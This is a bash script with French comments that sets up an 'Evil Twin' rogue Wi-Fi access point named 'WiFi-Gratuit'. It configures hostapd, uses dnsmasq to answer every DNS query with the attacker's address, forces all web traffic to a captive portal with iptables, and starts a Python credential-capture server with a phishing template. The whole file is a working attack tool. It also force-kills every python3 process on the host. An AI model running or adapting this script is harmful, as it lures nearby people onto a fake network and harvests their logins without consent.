#!/bin/bash

echo "=== Redémarrage complet Evil Twin avec portail captif ==="

# 1. Arrêter tout
echo "Arrêt de tous les services..."
sudo pkill -9 hostapd 2>/dev/null
sudo pkill -9 dnsmasq 2>/dev/null  
sudo pkill -9 python3 2>/dev/null
sudo systemctl stop apache2 2>/dev/null
sudo systemctl stop nginx 2>/dev/null
sleep 2

# 2. Nettoyer les interfaces
echo "Nettoyage des interfaces..."
sudo ip link set wlan1 down
sudo ip addr flush dev wlan1
sudo ip link set wlan1 up
sudo ip addr add 192.168.100.1/24 dev wlan1

# 3. Configuration hostapd pour l'Evil Twin
echo "Configuration hostapd..."
cat > /tmp/evil.conf <<EOF
interface=wlan1
driver=nl80211
ssid=WiFi-Gratuit
hw_mode=g
channel=11
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
EOF

# 4. Configuration dnsmasq
echo "Configuration dnsmasq..."
cat > /tmp/dnsmasq_evil.conf <<EOF
interface=wlan1
bind-interfaces
listen-address=192.168.100.1
dhcp-range=192.168.100.10,192.168.100.250,12h
dhcp-option=3,192.168.100.1
dhcp-option=6,192.168.100.1
address=/#/192.168.100.1
EOF

# 5. Configuration iptables pour le portail captif
echo "Configuration iptables..."
sudo iptables -t nat -F
sudo iptables -t nat -A PREROUTING -i wlan1 -p tcp --dport 80 -j DNAT --to-destination 192.168.100.1:80
sudo iptables -t nat -A PREROUTING -i wlan1 -p tcp --dport 443 -j DNAT --to-destination 192.168.100.1:80
sudo iptables -t nat -A PREROUTING -i wlan1 -p udp --dport 53 -j DNAT --to-destination 192.168.100.1:53

# 6. Démarrer dnsmasq
echo "Démarrage dnsmasq..."
sudo dnsmasq -C /tmp/dnsmasq_evil.conf

# 7. Démarrer hostapd
echo "Démarrage hostapd..."
sudo hostapd /tmp/evil.conf -B

# 8. Attendre un peu
sleep 3

# 9. Démarrer le serveur de capture Python
echo "Démarrage du serveur de capture..."
cd /home/kali/argos
export TEMPLATE_FILE="/home/kali/argos/templates/test_template.html"
sudo -E python3 capture_server.py